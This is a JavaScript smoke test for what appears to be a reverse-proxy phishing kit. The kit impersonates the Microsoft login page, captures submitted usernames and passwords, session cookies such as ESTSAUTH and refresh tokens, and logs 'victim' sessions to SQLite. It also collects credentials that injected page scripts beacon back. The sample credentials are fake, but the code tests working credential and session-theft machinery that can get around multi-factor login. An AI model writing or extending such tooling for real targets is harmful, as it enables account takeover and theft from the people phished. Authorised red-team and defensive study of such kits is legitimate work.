'use strict';

// Phase 4 smoke: a credential post through the proxy lands in SQLite, the jar
// snapshot is stored with it, and every typed extractor works.

import { execFile } from 'node:child_process';
import { createRequire } from 'node:module';
import fs from 'node:fs';
import path from 'node:path';

const require = createRequire(import.meta.url);
const ROOT = path.resolve(import.meta.dirname, '..');

function fail(msg) {
  process.stderr.write(`SMOKE-4-FAIL: ${msg}\n`);
  process.exit(1);
}

function curl(args) {
  return new Promise((resolve) => {
    execFile('curl.exe', args, { timeout: 90000, maxBuffer: 8 * 1024 * 1024 }, (err, stdout, stderr) => {
      resolve({ code: err ? (err.code ?? 1) : 0, out: stdout || '', err: stderr || '' });
    });
  });
}

const { openDb } = require('../src/main/db');
const { ProxyServer, compilePhishlet } = require('../src/main/proxy/server.js');
const { runCapture, parseForm, getDotPath, safeJson } = require('../src/main/proxy/capture.js');
const { CookieJar } = require('../src/main/proxy/cookies.js');

// --- 1. DB round-trip ------------------------------------------------------
const dbFile = path.join(ROOT, 'data', 'smoke-4.sqlite');
for (const suffix of ['', '-wal', '-shm', '.jsonl']) {
  try {
    fs.unlinkSync(`${dbFile}${suffix}`);
  } catch (err) {
    /* absent is fine */
  }
}
const db = openDb(dbFile);
if (!['sqlite', 'memory'].includes(db.kind)) fail(`unexpected store kind ${db.kind}`);

const now = Date.now();
db.ensureSession({ sessionId: 'unit1', phishlet: 'microsoft', host: 'login.sable.test', at: now, ip: '10.0.0.1', ua: 'UA/1', referer: 'https://lure.example/x' });
db.addCapture({ sessionId: 'unit1', at: now, kind: 'credential', name: 'username', value: 'alice@contoso.com', source: 'body_form', phishlet: 'microsoft' });
db.addCapture({ sessionId: 'unit1', at: now, kind: 'credential', name: 'password', value: 'Hunter2!', source: 'body_form', phishlet: 'microsoft' });
db.addSnapshot({ sessionId: 'unit1', at: now, reason: 'credential', cookies: [{ name: 'ESTSAUTH', value: 'x', domain: 'sable.test', path: '/' }] });

const back = db.getSession('unit1');
if (!back) fail('session did not round-trip');
if (back.captures.length !== 2) fail(`expected 2 captures, got ${back.captures.length}`);
if (back.snapshots.length !== 1) fail(`expected 1 snapshot, got ${back.snapshots.length}`);
if (back.status !== 'open') fail(`status should still be open, got ${back.status}`);
const pw = back.captures.find((c) => c.name === 'password');
if (!pw || pw.value !== 'Hunter2!') fail('password value not stored verbatim');
const latest = db.latestCookies('unit1');
if (!latest || latest.cookies[0].name !== 'ESTSAUTH') fail('latest snapshot not retrievable');

// --- 2. Typed extractors ---------------------------------------------------
const reqView = {
  method: 'POST',
  url: '/common/login?foo=bar&code=abc123',
  headers: { 'content-type': 'application/x-www-form-urlencoded', 'user-agent': 'UA/2' },
  bodyText: 'loginfmt=alice%40contoso.com&passwd=Hunter2%21&remember=1'
};
const jsonView = {
  method: 'POST',
  url: '/token',
  headers: { 'content-type': 'application/json' },
  bodyText: JSON.stringify({ access_token: 'at', refresh_token: 'rt-123', user: { email: 'bob@contoso.com' } })
};

const jar = new CookieJar();
jar.store('ESTSAUTH=jarvalue; Path=/; Secure; Domain=sable.test', {
  baseDomain: 'sable.test', phishHost: 'login.sable.test',
  origHost: 'login.microsoftonline.com', origDomains: ['microsoftonline.com']
});

const rules = [
  { name: 'username', where: 'body_form', path: 'loginfmt', kind: 'credential' },
  { name: 'password', where: 'body_form', path: 'passwd', kind: 'credential' },
  { name: 'ua', where: 'header', path: 'user-agent', kind: 'meta' },
  { name: 'urlcode', where: 'url', path: 'code', kind: 'meta' },
  { name: 'sess', where: 'cookie', path: 'ESTSAUTH', kind: 'cookie' },
  { name: 'absent', where: 'body_form', path: 'nope', kind: 'meta' }
];
const formResult = runCapture({ capture: rules }, reqView, jar);
const byName = Object.fromEntries(formResult.hits.map((h) => [h.name, h]));
if (byName.username?.value !== 'alice@contoso.com') fail('body_form username not decoded');
if (byName.password?.value !== 'Hunter2!') fail('body_form password not decoded');
if (byName.ua?.value !== 'UA/2') fail('header extractor failed');
if (byName.urlcode?.value !== 'abc123') fail('url extractor failed');
if (byName.sess?.value !== 'jarvalue') fail('cookie extractor failed');
if (!formResult.misses.some((m) => m.name === 'absent')) fail('missing field not reported as a miss');

const jsonResult = runCapture({
  capture: [
    { name: 'refresh_token', where: 'body_json', path: 'refresh_token', kind: 'token' },
    { name: 'email', where: 'body_json', path: 'user.email', kind: 'credential' }
  ]
}, { ...jsonView, bodyJson: safeJson(jsonView.bodyText) }, jar);
const jn = Object.fromEntries(jsonResult.hits.map((h) => [h.name, h]));
if (jn.refresh_token?.value !== 'rt-123') fail('body_json dot path failed');
if (jn.email?.value !== 'bob@contoso.com') fail('body_json nested dot path failed');

if (parseForm('a=1&b=%20x+y').get('b') !== ' x y') fail('form decoding wrong');
if (getDotPath({ a: { b: [{ c: 7 }] } }, 'a.b.0.c') !== 7) fail('array dot path failed');

// --- 3. Live proxy: credentials + cookies land in the DB -------------------
const certDir = path.join(ROOT, 'certs');
const liveDb = path.join(ROOT, 'data', 'smoke-4-live.sqlite');
for (const suffix of ['', '-wal', '-shm', '.jsonl']) {
  try {
    fs.unlinkSync(`${liveDb}${suffix}`);
  } catch (err) {
    /* absent is fine */
  }
}
const liveStore = openDb(liveDb);

const doc = {
  name: 'microsoft',
  base_domain: 'sable.test',
  proxy_hosts: [
    { orig_sub: 'login', domain: 'microsoftonline.com', phish_sub: 'login', landing: '/common/login' }
  ],
  auth_urls: ['/common/login', 'ProcessAuth'],
  credential_keys: { username: 'loginfmt', password: 'passwd' },
  capture: [
    { name: 'username', kind: 'credential', where: 'body_form', path: 'loginfmt' },
    { name: 'password', kind: 'credential', where: 'body_form', path: 'passwd' },
    // DOM-hook rules: the fluent frontend beacons JSON instead of posting.
    { name: 'username', kind: 'credential', where: 'body_json', path: 'username' },
    { name: 'password', kind: 'credential', where: 'body_json', path: 'password' },
    { name: 'ESTSAUTH', kind: 'cookie', where: 'cookie', path: 'ESTSAUTH' }
  ],
  inject_js: 'window.__p=1;',
  cloak: { enabled: false }
};

const captures = [];
const server = new ProxyServer({
  httpsPort: 18444,
  httpPort: 18081,
  certDir,
  db: liveStore,
  phishlets: [compilePhishlet(doc)],
  onCapture: (e) => captures.push(e)
});
await server.start();

const caPem = path.join(certDir, 'ca.pem');
const base = ['--resolve', 'login.sable.test:18444:127.0.0.1', '--cacert', caPem, '--ssl-no-revoke',
  '--silent', '--show-error', '--max-time', '60', '--compressed'];

// Prime a session (gets the proxy's session cookie + an M365 esctx).
const prime = await curl([...base, '-D', path.join(ROOT, '.tmp', 'h4.txt'), '-o', path.join(ROOT, '.tmp', 'b4.html'),
  '-c', path.join(ROOT, '.tmp', 'jar4.txt'), 'https://login.sable.test:18444/']);
if (prime.code !== 0) fail(`priming request failed: ${prime.err}`);

const jarText = fs.readFileSync(path.join(ROOT, '.tmp', 'jar4.txt'), 'utf8');
if (!jarText.includes('__sable_sid')) fail('proxy session cookie was not set');
if (!/esctx/i.test(jarText)) fail('upstream cookies did not land in the browser jar');

// Post credentials. Upstream may reject them (they are fake), but capture runs
// on the inbound request before forwarding, so the DB must have them either way.
const post = await curl([...base, '-b', path.join(ROOT, '.tmp', 'jar4.txt'), '-c', path.join(ROOT, '.tmp', 'jar4.txt'),
  '-X', 'POST', '-H', 'Content-Type: application/x-www-form-urlencoded',
  '--data', 'loginfmt=alice%40contoso.com&passwd=Hunter2%21&canary=1',
  '-o', path.join(ROOT, '.tmp', 'b4p.html'), '-w', '%{http_code}',
  'https://login.sable.test:18444/common/login']);
if (post.code !== 0) fail(`credential post failed: ${post.err}`);

const sessions = liveStore.listSessions({ limit: 10 });
if (sessions.length !== 1) fail(`expected 1 session, got ${sessions.length} (status=${post.out.trim()})`);
const sid = sessions[0].id;
const detail = liveStore.getSession(sid);
const names = detail.captures.map((c) => c.name);
if (!names.includes('username')) fail(`username missing; captures=${JSON.stringify(names)}`);
if (!names.includes('password')) fail(`password missing; captures=${JSON.stringify(names)}`);
const uname = detail.captures.find((c) => c.name === 'username');
if (uname.value !== 'alice@contoso.com') fail(`username value wrong: ${uname.value}`);
if (detail.status !== 'captured') fail(`session status should be captured, got ${detail.status}`);
if (detail.snapshots.length === 0) fail('jar snapshot was not stored with the capture');
if (!captures.some((c) => c.sessionId === sid)) fail('onCapture notification did not fire');

// The session cookie must survive the first response alongside upstream ones.
const headers4 = fs.readFileSync(path.join(ROOT, '.tmp', 'h4.txt'), 'utf8');
const setCookieCount = (headers4.match(/^set-cookie:/gim) || []).length;
if (setCookieCount < 2) fail(`expected proxy + upstream Set-Cookie, got ${setCookieCount}`);

// Request log tail must be queryable for the UI.
const tail = liveStore.requestLog(20);
if (tail.length === 0) fail('request log is empty');

// The DOM-hook beacon path: a JS-rendered frontend posts JSON to /.sable/beacon
// instead of submitting a form. A *different* victim, so the dedupe window of
// the first session cannot mask it.
const beaconSession = 'beacon-session-0001';
const beaconRes = await curl([...base, '-X', 'POST', '-H', 'Content-Type: application/json',
  '-H', `Cookie: __sable_sid=${beaconSession}`,
  '--data', JSON.stringify({ reason: 'submit', step: 'password', username: 'bob@contoso.com', password: 'S3cret!', url: 'https://mslogin.sable.test/' }),
  '-o', 'NUL', '-w', '%{http_code}', 'https://login.sable.test:18444/.sable/beacon']);
if (beaconRes.code !== 0) fail(`beacon post failed: ${beaconRes.err}`);
if (beaconRes.out.trim() !== '204') fail(`beacon returned ${beaconRes.out.trim()}, expected 204`);

const beaconDetail = liveStore.getSession(beaconSession);
if (!beaconDetail) fail('beacon did not create a session');
const beaconNames = beaconDetail.captures.map((c) => c.name);
if (!beaconNames.includes('username')) fail(`beacon lost the username: ${JSON.stringify(beaconNames)}`);
if (!beaconNames.includes('password')) fail(`beacon lost the password: ${JSON.stringify(beaconNames)}`);
if (beaconDetail.captures.find((c) => c.name === 'username').value !== 'bob@contoso.com') {
  fail('beacon username value wrong');
}

// Beaconing the same values again inside the dedupe window must not duplicate.
await curl([...base, '-X', 'POST', '-H', 'Content-Type: application/json',
  '-H', `Cookie: __sable_sid=${beaconSession}`,
  '--data', JSON.stringify({ reason: 'blur', username: 'bob@contoso.com', password: 'S3cret!' }),
  '-o', 'NUL', 'https://login.sable.test:18444/.sable/beacon']);
const afterDedupe = liveStore.getSession(beaconSession);
if (afterDedupe.captures.length !== beaconDetail.captures.length) {
  fail(`dedupe failed: ${beaconDetail.captures.length} -> ${afterDedupe.captures.length}`);
}

// A malformed beacon must 204, not 500.
const junkBeacon = await curl([...base, '-X', 'POST', '-H', 'Content-Type: application/json',
  '-H', `Cookie: __sable_sid=${beaconSession}`, '--data', '<not json>',
  '-o', 'NUL', '-w', '%{http_code}', 'https://login.sable.test:18444/.sable/beacon']);
if (junkBeacon.out.trim() !== '204') fail(`junk beacon returned ${junkBeacon.out.trim()}`);

const totalSessions = liveStore.count();
const beaconCaptures = beaconDetail.captures.length;

await server.stop();
db.close();
liveStore.close();

process.stdout.write(
  `SMOKE-4-PASS store=${liveStore.kind} sessions=${totalSessions} ` +
  `captures=${detail.captures.length} snapshots=${detail.snapshots.length} ` +
  `cookies=${detail.snapshots[0].cookies.length} logRows=${tail.length} ` +
  `beacon=${beaconCaptures} extractors=body_form,body_json,header,cookie,url\n`
);
process.exit(0);
